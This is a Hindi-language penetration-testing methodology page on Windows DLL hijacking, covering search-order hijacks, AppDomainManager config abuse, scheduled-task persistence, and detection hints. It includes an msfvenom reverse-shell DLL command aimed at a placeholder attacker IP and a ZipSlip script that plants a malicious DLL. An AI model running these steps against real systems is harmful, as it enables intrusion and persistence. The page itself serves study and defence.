# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL हाइजैकिंग

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>मूल जानकारी

DLL हाइजैकिंग में किसी विश्वसनीय एप्लिकेशन से एक दुर्भावनापूर्ण DLL लोड करवाने के लिए उसमें हेरफेर किया जाता है। इस शब्द में **DLL स्पूफिंग, इंजेक्शन और साइड-लोडिंग** जैसी कई रणनीतियाँ शामिल हैं। इसका मुख्य रूप से कोड निष्पादन और स्थायित्व हासिल करने के लिए, और कम सामान्यतः विशेषाधिकार बढ़ाने के लिए उपयोग किया जाता है। हालाँकि यहाँ विशेषाधिकार बढ़ाने पर ध्यान दिया गया है, लेकिन उद्देश्यों के अनुसार हाइजैकिंग का तरीका एक जैसा रहता है।

### <span class="translation-source-anchor" id="common-techniques"></span>सामान्य तकनीकें

DLL हाइजैकिंग के लिए कई तरीके अपनाए जाते हैं। उनकी प्रभावशीलता इस बात पर निर्भर करती है कि एप्लिकेशन DLL लोड करने की कौन-सी रणनीति अपनाता है:<sup>[[4]](#references)</sup>

1. **DLL बदलना**: असली DLL को दुर्भावनापूर्ण DLL से बदलना। मूल DLL की कार्यक्षमता बनाए रखने के लिए वैकल्पिक रूप से DLL प्रॉक्सींग का उपयोग किया जा सकता है।
2. **DLL खोज-क्रम हाइजैकिंग**: दुर्भावनापूर्ण DLL को वैध DLL से पहले खोजे जाने वाले पथ में रखना और एप्लिकेशन के खोज क्रम का लाभ उठाना।
3. **फैंटम DLL हाइजैकिंग**: ऐसा दुर्भावनापूर्ण DLL बनाना जिसे एप्लिकेशन यह सोचकर लोड करे कि वह कोई आवश्यक, लेकिन मौजूद न होने वाली DLL है।
4. **DLL रीडायरेक्शन**: एप्लिकेशन को दुर्भावनापूर्ण DLL की ओर निर्देशित करने के लिए `%PATH%` जैसे खोज पैरामीटर या `.exe.manifest` / `.exe.local` फ़ाइलें संशोधित करना।
5. **WinSxS DLL बदलना**: WinSxS डायरेक्टरी में वैध DLL को उसके दुर्भावनापूर्ण समकक्ष से बदलना। यह तरीका अक्सर DLL साइड-लोडिंग से जुड़ा होता है।
6. **रिलेटिव पाथ DLL हाइजैकिंग**: दुर्भावनापूर्ण DLL को कॉपी किए गए एप्लिकेशन के साथ, उपयोगकर्ता-नियंत्रित डायरेक्टरी में रखना। यह बाइनरी प्रॉक्सी निष्पादन तकनीकों जैसा है।

कोई एप्लिकेशन अपना **DLL लोडर** भी लागू कर सकता है। कोई विशेषाधिकार-प्राप्त प्रक्रिया `Libraries` या `Plugins` जैसी चाइल्ड डायरेक्टरी की फ़ाइलों की सूची बना सकती है और चुनी गई DLL को किसी सहायक प्रोग्राम को दे सकती है। यह सामान्य Windows DLL खोज-क्रम से स्वतंत्र होता है। यदि कोई दूसरा खाता उस सटीक डायरेक्टरी में फ़ाइलें बना सकता है, तो इसे जाँच-पड़ताल का संकेत मानें: प्रक्रिया की पहचान, डायरेक्टरी की प्रभावी ACL, फ़ाइल चुनने का नियम और लोड ऑपरेशन तक पहुँच की पुष्टि करें। किसी एक्ज़ीक्यूटेबल के पास की डायरेक्टरी में लिखने की अनुमति होना यह साबित नहीं करता कि प्रक्रिया वहाँ से DLL लोड करती है।

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>इंस्टॉलेशन के बाद PE इंपोर्ट ग्राफ्टिंग

पारंपरिक साइड-लोडिंग में विश्वसनीय PE को अपरिवर्तित रखा जाता है और DLL नाम का समाधान अपने पक्ष में किया जाता है। इसके विपरीत, **इंपोर्ट ग्राफ्टिंग** में विश्वसनीय प्रोग्राम द्वारा पहले से लोड किए गए PE को संशोधित किया जाता है। हमलावर अपने नियंत्रण वाली DLL के लिए एक इंपोर्ट डिस्क्रिप्टर और उससे जुड़ी लुकअप/IAT प्रविष्टियाँ जोड़ता है। जब Windows उस निर्भरता का क्रमिक रूप से समाधान करता है, तो वह जोड़ी गई DLL को मैप करके उसका आरंभीकरण कोड अन्यथा वैध प्रक्रिया के भीतर चलाता है। यह डिस्क पर मौजूद PE में संशोधन है; यह किसी लाइव IAT फ़ंक्शन पॉइंटर को रनटाइम हुक से बदलने जैसी प्रक्रिया नहीं है।<sup>[[31]](#references)[[32]](#references)</sup>

संशोधित PE, उपयोगकर्ता या Task Scheduler द्वारा लॉन्च किए गए एक्ज़ीक्यूटेबल के बजाय, बीच में आने वाली कोई विक्रेता DLL हो सकती है। इसे दोबारा इस्तेमाल किया जा सकने वाला क्रम इस प्रकार है:<sup>[[32]](#references)</sup>

1. वैध एक्ज़ीक्यूटेबल और उसकी निर्भरताओं को हमलावर-नियंत्रित डायरेक्टरी में कॉपी करें।
2. एक निर्भरता की इम्पोर्ट संरचनाओं में बदलाव करें, ताकि वे दुर्भावनापूर्ण DLL को संदर्भित करें, जबकि निर्भरता के अपेक्षित एक्सपोर्ट और सामान्य व्यवहार बरकरार रहें।
3. वैध एक्ज़ीक्यूटेबल शुरू करने के लिए ऑटोरन या शेड्यूल्ड टास्क कॉन्फ़िगर करें। लोडर बदली हुई निर्भरता और फिर नई इम्पोर्ट की गई DLL को मैप करता है। टास्क की गणना के लिए [ऑटोरन के माध्यम से प्रिविलेज एस्केलेशन](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) देखें।
4. महँगा काम `DllMain` में न करें; देखे गए लोडर ने एक वर्कर थ्रेड बनाया और वहाँ चरणबद्ध डिक्रिप्शन जारी रखा।

यह विक्रेता-पक्ष की सप्लाई-चेन में सेंध से अलग है, क्योंकि विक्रेता का पैकेज साफ़ है और इम्पोर्ट में बदलाव इंस्टॉलेशन के बाद होता है। स्टेज की गई डायरेक्टरी के हर मॉड्यूल की जाँच करें, सिर्फ़ होस्ट EXE की नहीं: निर्भरताओं की इम्पोर्ट सूचियों और हैश की किसी ज्ञात-सही इंस्टॉलेशन से तुलना करें, हस्ताक्षरों की पुष्टि करें, और अप्रत्याशित रूप से लिखने योग्य स्थानों, जैसे `C:\ProgramData`, से लॉन्च किए गए विक्रेता के बाइनरी की जाँच करें। ऐसी डायरेक्टरी में कॉपी किए गए क्रैश रिपोर्टर या अपडेटर की ओर संकेत करने वाला शेड्यूल्ड टास्क जाँच के लिए विशेष रूप से उपयोगी सुराग है।<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager हाइजैकिंग (`<exe>.config` + हमलावर की असेंबली)

क्लासिक DLL साइडलोडिंग, किसी विश्वसनीय **.NET Framework** प्रक्रिया से हमलावर का कोड लोड करवाने का एकमात्र तरीका नहीं है। यदि लक्ष्य एक्ज़ीक्यूटेबल **मैनेज्ड** एप्लिकेशन है, तो CLR एक्ज़ीक्यूटेबल के नाम वाली **एप्लिकेशन कॉन्फ़िगरेशन फ़ाइल** भी देखता है (उदाहरण के लिए `Setup.exe.config`)। उस फ़ाइल में कस्टम **AppDomainManager** परिभाषित किया जा सकता है। यदि कॉन्फ़िगरेशन EXE के पास रखी हमलावर-नियंत्रित असेंबली की ओर संकेत करता है, तो CLR उसे **एप्लिकेशन के सामान्य कोड पथ से पहले** लोड करता है और वह विश्वसनीय प्रक्रिया के भीतर चलता है।<sup>[[24]](#references)</sup>

Microsoft की .NET Framework कॉन्फ़िगरेशन स्कीमा के अनुसार, कस्टम मैनेजर का उपयोग करने के लिए `<appDomainManagerAssembly>` और `<appDomainManagerType>` दोनों मौजूद होने चाहिए।<sup>[[16]](#references)[[17]](#references)</sup>

न्यूनतम कॉन्फ़िगरेशन:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

न्यूनतम मैनेजर:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

व्यावहारिक सुझाव:
- यह तकनीक **विशेष रूप से .NET Framework** के लिए है। यह Win32 DLL खोज क्रम पर नहीं, बल्कि CLR द्वारा कॉन्फ़िगरेशन को पार्स करने पर निर्भर करती है।
- होस्ट वास्तव में **मैनेज्ड EXE** होना चाहिए। त्वरित जाँच: `sigcheck -m target.exe`, `corflags target.exe`, या PE मेटाडेटा में **CLR Runtime Header** देखें।
- कॉन्फ़िगरेशन फ़ाइल का नाम एक्ज़ीक्यूटेबल के नाम से बिल्कुल मेल खाना चाहिए (`<binary>.config`) और आम तौर पर यह **EXE के पास** होती है।
- यह **हस्ताक्षरित Microsoft/विक्रेता बाइनरी** के साथ उपयोगी है, क्योंकि विश्वसनीय EXE में कोई बदलाव नहीं होता, जबकि दुर्भावनापूर्ण मैनेज्ड असेंबली प्रक्रिया के भीतर चलती है।
- यदि आपके पास पहले से लिखने योग्य इंस्टॉलर/अपडेट डायरेक्टरी है, तो AppDomainManager हाइजैकिंग को **पहले चरण** के रूप में इस्तेमाल किया जा सकता है, जिसके बाद आगे के चरणों के लिए क्लासिक DLL साइडलोडिंग या रिफ्लेक्टिव लोडिंग की जा सकती है।

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>कॉन्फ़िगरेशन-फ़ाइल गैजेट के रूप में हस्ताक्षरित AppDomainManager प्रकार

ऊपर बताए गए सामान्य AppDomainManager कॉन्फ़िगरेशन हाइजैक में हमलावर की असेंबली की ओर संकेत किया जाता है। .NET Framework का एक अलग तरीका **हस्ताक्षरित असेंबली** का उपयोग करता है, जिसे होस्ट के साथ रखा जाता है या अन्यथा खोजा जा सकता है, और जिसका मैनेजर प्रकार हमलावर-नियंत्रित साइडकार डेटा पढ़ता है। हमलावर को अब भी मैनेज्ड होस्ट की पास की `.exe.config` फ़ाइल और द्वितीयक फ़ाइलों पर नियंत्रण चाहिए; चुनी गई असेंबली पर हस्ताक्षर होने से उसका कॉन्फ़िगरेशन इनपुट सुरक्षित नहीं हो जाता। कॉन्फ़िगरेशन तंत्र स्थापित AppDomainManager व्यवहार है, जबकि नीचे वर्णित हस्ताक्षरित-प्रकार की चेनिंग NetamLoader विश्लेषण में देखी गई थी।<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

उस श्रृंखला में, कॉन्फ़िगरेशन `Microsoft.HostIntegration.Connectors` से `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` चुनता है। इसका आरंभीकरण एप्लिकेशन डायरेक्टरी में `fabric.config` खोजता है। एक `customType` प्रविष्टि `System.Resources.ResXResourceSet` का नाम देती है और उसके कंस्ट्रक्टर आर्ग्युमेंट के रूप में `Resources.resx` देती है, जिससे हमलावर द्वारा बनाई गई मैनेजर DLL भेजे बिना संसाधन पार्सर तक पहुँचा जा सकता है। इसके लिए ज़रूरी है कि AppFabric-संबंधित हस्ताक्षरित असेंबली और नामित फ़्रेमवर्क क्लास लक्ष्य पर resolve हों; यह किसी भी managed EXE का सार्वभौमिक गुण नहीं है।<sup>[[35]](#references)</sup> कॉन्फ़िगर किए गए AppDomainManager के लिए पूर्ण-विश्वास वाला एप्लिकेशन भी आवश्यक है; अन्यथा CLR `TypeLoadException` फेंकता है।<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` की सामग्री केवल डेटा फ़ाइल नहीं, बल्कि डीसिरियलाइज़ेशन सिंक है; देखें [RESX से BinaryFormatter और XAML तक](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)। रिपोर्ट किए गए चरण में, XAML लोडर ने अपनी AES कुंजी **होस्ट की पूरी कमांड लाइन को लोअरकेस में बदलकर** उसके SHA-256 हैश से भी निकाली और डिकोड किए गए ब्लॉब के पहले 16 बाइट को IV के रूप में इस्तेमाल किया। इसलिए अलग कमांड लाइन के साथ फ़ाइलों को फिर से चलाने पर अगला XAML लोड होने से पहले डिक्रिप्शन विफल हो जाता है।<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>डाउनलोडर + शेड्यूल्ड-टास्क बूटस्ट्रैप के रूप में AppDomainManager

घुसपैठ का एक व्यावहारिक तरीका यह है कि विश्वसनीय managed EXE के साथ एक दुर्भावनापूर्ण `*.config` और एक दुर्भावनापूर्ण AppDomainManager DLL जोड़ी जाए, जो केवल **छोटे बूटस्ट्रैपर** का काम करे:<sup>[[25]](#references)</sup>

1. उपयोगकर्ता किसी विश्वसनीय दिखने वाले स्थान, जैसे `%USERPROFILE%\Downloads`, से हस्ताक्षरित .NET इंस्टॉलर या अपडेटर लॉन्च करता है।
2. साथ वाली config फ़ाइल CLR से हमलावर की असेंबली को वैध ऐप लॉजिक शुरू होने से **पहले** लोड करवाती है।
3. दुर्भावनापूर्ण मैनेजर **पाथ गेट** लागू करता है (उदाहरण के लिए, केवल तभी आगे बढ़ना जब होस्ट EXE `Downloads` से चल रहा हो, और दूसरे चरण को केवल `%LOCALAPPDATA%` से चलने देना)।
4. जाँच सफल होने पर, यह वास्तविक पेलोड को `%LOCALAPPDATA%\PerfWatson2.exe` जैसे उपयोगकर्ता द्वारा लिखे जा सकने वाले पाथ पर डाउनलोड करता है और शेड्यूल्ड टास्क के ज़रिए स्थायित्व स्थापित करता है।

यह वैरिएंट क्यों मायने रखता है:
- हस्ताक्षरित होस्ट EXE अपरिवर्तित रहता है, इसलिए केवल मुख्य बाइनरी का हैश जाँचने वाली प्रारंभिक जाँच में समझौता पकड़ में नहीं आ सकता।
- सरल **पाथ-आधारित विश्लेषण-विरोधी तकनीक** आम है: ZIP/EXE/DLL की तिकड़ी को Desktop, Temp या सैंडबॉक्स पाथ पर ले जाने से जानबूझकर श्रृंखला टूट सकती है।
- पहले चरण की AppDomainManager DLL छोटी और कम शोर वाली रह सकती है, जबकि वास्तविक इम्प्लांट बाद में प्राप्त किया जाता है।

इस पैटर्न के साथ अक्सर दिखने वाला न्यूनतम स्थायित्व उदाहरण:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` का अर्थ उस उपयोगकर्ता/सत्र के लिए **उपलब्ध सर्वोच्च स्तर** है; यह अपने आप में SYSTEM विशेषाधिकार तक पहुँचना सुनिश्चित नहीं करता।
- इस तकनीक को अक्सर पारंपरिक missing-DLL खोज-क्रम हाइजैकिंग के बजाय **.NET config के दुरुपयोग के ज़रिए निष्पादन/स्थायित्व** के रूप में वर्गीकृत करना अधिक उपयुक्त है, हालाँकि ऑपरेटर अक्सर दोनों को जोड़ते हैं।

पता लगाने के संकेत:
- **ZIP निकालने के पाथ**, `Downloads`, `%TEMP%` या अन्य उपयोगकर्ता द्वारा लिखे जा सकने वाले फ़ोल्डरों से लॉन्च किए गए हस्ताक्षरित .NET executable, जिनके साथ **उसी स्थान पर मौजूद** `<exe>.config` हो।
- ऐसे नए शेड्यूल किए गए कार्य, जिनकी कार्रवाई `%LOCALAPPDATA%`, `%APPDATA%` या `Downloads` की ओर निर्देशित होती है और जिनके नाम ब्राउज़र/विक्रेता अपडेटर जैसे दिखते हैं।
- कम समय तक चलने वाली प्रबंधित बूटस्ट्रैप प्रक्रियाएँ, जो तुरंत एक और EXE डाउनलोड करती हैं और फिर `schtasks.exe` को शुरू करती हैं।
- ऐसे नमूने, जो तब तक जल्दी बंद हो जाते हैं जब तक निष्पादन योग्य फ़ाइल का पथ किसी अपेक्षित उपयोगकर्ता-प्रोफ़ाइल निर्देशिका से मेल न खाए।

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>साइडलोडिंग चेन को फिर से शुरू करने के लिए किसी मौजूदा शेड्यूल किए गए कार्य को हाईजैक करना

स्थायित्व की तलाश में केवल **नया कार्य बनाने** पर ध्यान न दें। कुछ घुसपैठ समूह तब तक प्रतीक्षा करते हैं, जब तक कोई वैध इंस्टॉलर **सामान्य अपडेटर कार्य** न बना दे, और फिर **कार्य की कार्रवाई को बदल देते हैं** , ताकि मौजूदा नाम, लेखक और ट्रिगर डिफेंडरों को परिचित लगें।

दोबारा इस्तेमाल की जा सकने वाली कार्यप्रणाली:
1. वैध सॉफ़्टवेयर इंस्टॉल करें/चलाएँ और उस कार्य की पहचान करें जिसे वह सामान्यतः बनाता है।
2. कार्य का XML निर्यात करें और मौजूदा `<Exec><Command>` / `<Arguments>` मान नोट करें।<sup>[[23]](#references)</sup>
3. केवल कार्रवाई बदलें, ताकि कार्य उपयोगकर्ता द्वारा लिखी जा सकने वाली स्टेजिंग निर्देशिका से आपका **विश्वसनीय होस्ट EXE** शुरू करे, जो फिर वास्तविक पेलोड को साइडलोड करे या AppDomain के ज़रिए लोड करे।
4. स्थायित्व का कोई नया स्पष्ट निशान बनाने के बजाय उसी कार्य नाम को फिर से पंजीकृत करें।

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

यह ज़्यादा छिपा हुआ क्यों है:
- कार्य का नाम अब भी वैध लग सकता है (उदाहरण के लिए, किसी विक्रेता का अपडेटर)।
- **Task Scheduler सेवा** इसे शुरू करती है, इसलिए पैरेंट/पूर्वज सत्यापन में अक्सर `explorer.exe` के बजाय अपेक्षित शेड्यूलिंग चेन दिखाई देती है।
- जो DFIR टीमें केवल **नए कार्य नामों** की तलाश करती हैं, वे ऐसे कार्य को चूक सकती हैं जिसका पंजीकरण पहले से मौजूद था, लेकिन जिसकी कार्रवाई अब `%LOCALAPPDATA%`, `%APPDATA%` या हमलावर-नियंत्रित किसी अन्य पथ की ओर निर्देशित है।

तेज़ी से जाँच के लिए संकेत:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- `C:\Windows\System32\Tasks\*` XML और `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` मेटाडेटा की तुलना एक आधाररेखा से करें।
- जब **विक्रेता के अपडेटर जैसा दिखने वाला कार्य** **उपयोगकर्ता द्वारा लिखी जा सकने वाली निर्देशिकाओं** से चलता हो या साथ में मौजूद `*.config` फ़ाइल वाली .NET EXE लॉन्च करता हो, तो अलर्ट दें।

> [!TIP]
> HTML स्टेजिंग, AES-CTR कॉन्फ़िगरेशन और .NET इम्प्लांट को DLL साइडलोडिंग के साथ जोड़ने वाली चरण-दर-चरण चेन के लिए नीचे दी गई कार्यप्रणाली देखें।

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>साइडलोड किए गए चरण को सेवा कमांड लाइन से जोड़ना

साइडलोड की गई DLL के लिए अपेक्षित होस्ट EXE और DLL नाम से अधिक की आवश्यकता हो सकती है। Mandiant ने ऐसे लोडर का वर्णन किया जो पेलोड डिक्रिप्शन को कमांड-लाइन आर्ग्युमेंट और उसके होस्ट एक्ज़ीक्यूटेबल के नाम से जोड़ता है।<sup>[[33]](#references)</sup> बाद की एक सेवा-समर्थित चेन में, कॉपी किए गए वैध होस्ट ने पास की `mscoree.dll` लोड की, जिसने `LockClrVersion` एक्सपोर्ट किया और अपनी एम्बेडेड स्टेज को तभी डिक्रिप्ट किया, जब सेवा आर्ग्युमेंट और होस्ट एक्ज़ीक्यूटेबल के बेसनेम से AES-128 कुंजी बनाई गई। हर इनपुट को 16 बाइट तक छोटा किया गया या NUL से पैड किया गया; बाइट-दर-बाइट कुंजी थी `argument XOR embedded_key XOR executable_basename`, फिर पेलोड को बिना पैडिंग के AES-CBC से डिक्रिप्ट किया गया। होस्ट का नाम बदलने या उसे अपेक्षित आर्ग्युमेंट के बिना चलाने से कुंजी बदल जाती है और यह चरण डिक्रिप्ट नहीं हो पाता, भले ही DLL लोड होती रहे। इस वैरिएंट को पुनः बनाने या उसका विश्लेषण करने के लिए कमांड-लाइन आर्ग्युमेंट और बेसनेम को हूबहू सुरक्षित रखें।<sup>[[34]](#references)</sup>

यह सामान्य DLL साइड-लोडिंग के ऊपर लागू किया गया **पेलोड गेट** है, न कि DLL खोज-क्रम का कोई नया नियम या अपने आप में विशेषाधिकार-वृद्धि का कोई प्रिमिटिव। सेवा का सुरक्षा संदर्भ परिणामी विशेषाधिकार स्तर निर्धारित करता है। [GitHub इश्यू/फ़ाइल C2 वर्कफ़्लो](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) में बाद के ट्रांसपोर्ट का अलग से दस्तावेज़ीकरण है।<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>गायब DLL ढूँढ़ना

सिस्टम में गायब DLL ढूँढ़ने का सबसे आम तरीका है Sysinternals से [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) चलाना और **ये** **दो फ़िल्टर सेट** करना:

![सामान्य तकनीकें - गायब DLL ढूँढ़ना: सिस्टम में गायब DLL ढूँढ़ने का सबसे आम तरीका है Sysinternals से procmon चलाना और ये दो फ़िल्टर सेट करना](<../../../images/image (961).png>)

![सामान्य तकनीकें - गायब DLL ढूँढ़ना: सिस्टम में गायब DLL ढूँढ़ने का सबसे आम तरीका है Sysinternals से procmon चलाना और ये दो फ़िल्टर सेट करना](<../../../images/image (230).png>)

और केवल **फ़ाइल सिस्टम गतिविधि** दिखाएँ:

![सामान्य तकनीकें - गायब DLL ढूँढ़ना: और केवल फ़ाइल सिस्टम गतिविधि दिखाएँ](<../../../images/image (153).png>)

अगर आप **आम तौर पर गायब DLL** ढूँढ़ रहे हैं, तो इसे कुछ **सेकंड** तक **चलने दें**।\
अगर आप **किसी विशिष्ट एक्ज़ीक्यूटेबल में गायब DLL** ढूँढ़ रहे हैं, तो **"Process Name" "contains" `<exec name>`** जैसा एक और फ़िल्टर सेट करें, उसे चलाएँ और इवेंट कैप्चर करना बंद कर दें।<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>गायब DLL का शोषण

विशेषाधिकार बढ़ाने के लिए ऐसी **DLL ढूँढ़ें जिसे कोई विशेषाधिकार-प्राप्त प्रक्रिया उस स्थान से लोड करने की कोशिश करती हो** जहाँ आप लिख सकते हैं। ऐसा तब हो सकता है जब आपका नियंत्रण उस डायरेक्टरी पर हो जिसे वैध DLL वाली डायरेक्टरी से पहले खोजा जाता है, या जब अनुरोधित DLL मौजूद न हो और आप खोजी जाने वाली डायरेक्टरियों में से किसी एक में लिख सकते हों।

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL खोज-क्रम

**Microsoft के** [**दस्तावेज़ीकरण**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **में आप विशेष रूप से देख सकते हैं कि DLL कैसे लोड की जाती हैं।**

**Windows एप्लिकेशन** DLL खोजने के लिए एक निश्चित क्रम का पालन करते हुए **पहले से निर्धारित खोज पथों** का उपयोग करते हैं। DLL हाइजैकिंग की समस्या तब उत्पन्न होती है जब किसी हानिकारक DLL को इन डायरेक्टरियों में से किसी एक में रणनीतिक रूप से रखा जाता है, ताकि वह असली DLL से पहले लोड हो जाए। इससे बचने का एक उपाय यह सुनिश्चित करना है कि एप्लिकेशन आवश्यक DLL का संदर्भ देते समय पूर्ण पथों का उपयोग करे।

नीचे **32-बिट सिस्टम में DLL खोज-क्रम** दिया गया है:

1. वह डायरेक्टरी जहाँ से एप्लिकेशन लोड हुआ था।
2. सिस्टम डायरेक्टरी। इस डायरेक्टरी का पथ पाने के लिए [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) फ़ंक्शन का उपयोग करें।(_C:\Windows\System32_)
3. 16-बिट सिस्टम डायरेक्टरी। इस डायरेक्टरी का पथ पाने वाला कोई फ़ंक्शन नहीं है, लेकिन इसकी खोज की जाती है। (_C:\Windows\System_)
4. Windows डायरेक्टरी। इस डायरेक्टरी का पथ पाने के लिए [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) फ़ंक्शन का उपयोग करें।
   1. (_C:\Windows_)
5. वर्तमान डायरेक्टरी।
6. PATH एनवायरनमेंट वेरिएबल में सूचीबद्ध डायरेक्टरियाँ। ध्यान दें कि इसमें **App Paths** रजिस्ट्री कुंजी द्वारा निर्दिष्ट प्रति-ऐप्लिकेशन पथ शामिल नहीं है। DLL खोज पथ की गणना करते समय **App Paths** कुंजी का उपयोग नहीं किया जाता।

**SafeDllSearchMode** सक्षम होने पर यह **डिफ़ॉल्ट** खोज क्रम होता है। इसे अक्षम करने पर वर्तमान डायरेक्टरी दूसरे स्थान पर आ जाती है। इस सुविधा को अक्षम करने के लिए, **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** रजिस्ट्री मान बनाएँ और उसे 0 पर सेट करें (डिफ़ॉल्ट रूप से यह सक्षम होता है)।

यदि [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) फ़ंक्शन को **LOAD_WITH_ALTERED_SEARCH_PATH** के साथ कॉल किया जाता है, तो खोज उस निष्पादन योग्य मॉड्यूल की डायरेक्टरी से शुरू होती है जिसे **LoadLibraryEx** लोड कर रहा है।

अंततः, किसी DLL को नाम के बजाय पूर्ण पथ से लोड किया जा सकता है। उस स्थिति में, Windows DLL के लिए केवल उसी पथ पर देखता है; नाम से अनुरोधित निर्भरताएँ फिर भी लागू खोज क्रम का पालन करती हैं।

खोज क्रम बदलने के अन्य तरीके भी हैं, लेकिन मैं यहाँ उन्हें समझाने वाला नहीं हूँ।

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>मनमाने फ़ाइल-लेखन को अनुपलब्ध-DLL हाइजैक से जोड़ना

**संबंधित तकनीक:** [विशेषाधिकार-प्राप्त सुधार के विरुद्ध oplock-नियंत्रित माउंट-पॉइंट स्विचिंग](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation)।

1. DLL के उन नामों को इकट्ठा करने के लिए **ProcMon** फ़िल्टर (`Process Name` = लक्ष्य EXE, `Path` का अंत `.dll` से होता हो, `Result` = `NAME NOT FOUND`) इस्तेमाल करें जिन्हें प्रक्रिया खोजती है लेकिन पा नहीं पाती।<sup>[[14]](#references)</sup>
2. यदि बाइनरी **शेड्यूल/सेवा** के रूप में चलती है, तो उन नामों में से किसी एक वाली DLL को **ऐप्लिकेशन डायरेक्टरी** (खोज क्रम में स्थान #1) में रखने पर वह अगले निष्पादन में लोड हो जाएगी। एक .NET स्कैनर मामले में, वास्तविक प्रति को `C:\Program Files\dotnet\fxr\...` से लोड करने से पहले प्रक्रिया ने `C:\samples\app\` में `hostfxr.dll` खोजी।
3. किसी भी एक्सपोर्ट वाली एक पेलोड DLL बनाएँ (उदाहरण के लिए, रिवर्स शेल): `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`।
4. यदि आपका प्रिमिटिव **ZipSlip-शैली का मनमाना लेखन** है, तो ऐसी ZIP बनाएँ जिसकी एंट्री एक्सट्रैक्शन डायरेक्टरी से बाहर निकल जाए, ताकि DLL ऐप फ़ोल्डर में पहुँचे:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. आर्काइव को निगरानी वाले इनबॉक्स/शेयर पर पहुँचाएँ; जब शेड्यूल किया गया टास्क प्रक्रिया को फिर से लॉन्च करेगा, तो वह दुर्भावनापूर्ण DLL लोड करके सेवा खाते के रूप में आपका कोड चलाएगी।

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>कॉन्फ़िगरेशन-आधारित प्लेसमेंट द्वारा DLL साइड-लोड डायरेक्टरी में पहुँचाना

